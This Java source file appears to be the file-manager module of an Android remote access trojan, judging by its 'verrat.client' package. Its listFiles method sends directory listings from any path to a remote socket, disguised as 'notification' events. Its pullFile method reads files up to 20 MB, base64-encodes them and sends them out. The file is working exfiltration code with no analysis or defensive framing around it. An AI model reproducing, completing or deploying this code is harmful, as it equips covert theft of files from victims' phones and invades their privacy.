package com.verrat.client.modules;

import android.content.Context;
import android.util.Base64;
import android.util.Log;
import com.verrat.client.utils.SocketClient;
import org.json.JSONArray;
import org.json.JSONObject;

import java.io.File;
import java.io.FileInputStream;

public class FileManager {
    private static final String TAG = "FileManager";
    private final Context ctx;

    public FileManager(Context ctx) { this.ctx = ctx; }

    public void listFiles(String path, SocketClient socket) {
        try {
            File dir = new File(path);
            JSONArray arr = new JSONArray();
            if (dir.exists() && dir.isDirectory()) {
                File[] files = dir.listFiles();
                if (files != null) {
                    for (File f : files) {
                        JSONObject obj = new JSONObject();
                        obj.put("name",  f.getName());
                        obj.put("size",  f.length());
                        obj.put("isDir", f.isDirectory());
                        obj.put("path",  f.getAbsolutePath());
                        arr.put(obj);
                    }
                }
            }
            socket.emitData("notification", new JSONArray().put(
                new JSONObject()
                    .put("app",   "files")
                    .put("title", "ls " + path)
                    .put("body",  arr.toString())));
        } catch (Exception e) {
            Log.e(TAG, "listFiles: " + e.getMessage());
        }
    }

    public void pullFile(String path, SocketClient socket) {
        try {
            File f = new File(path);
            if (!f.exists() || f.isDirectory()) return;
            // limit: 20 MB
            if (f.length() > 20 * 1024 * 1024) return;

            byte[] data = new byte[(int) f.length()];
            try (FileInputStream fis = new FileInputStream(f)) {
                fis.read(data);
            }
            String b64 = Base64.encodeToString(data, Base64.NO_WRAP);
            JSONObject payload = new JSONObject();
            payload.put("name", f.getName());
            payload.put("data", b64);
            payload.put("mime", guessMime(f.getName()));
            socket.emitData("file", payload);
        } catch (Exception e) {
            Log.e(TAG, "pullFile: " + e.getMessage());
        }
    }

    private String guessMime(String name) {
        if (name.endsWith(".jpg") || name.endsWith(".jpeg")) return "image/jpeg";
        if (name.endsWith(".png"))  return "image/png";
        if (name.endsWith(".pdf"))  return "application/pdf";
        if (name.endsWith(".mp4"))  return "video/mp4";
        if (name.endsWith(".txt"))  return "text/plain";
        return "application/octet-stream";
    }
}
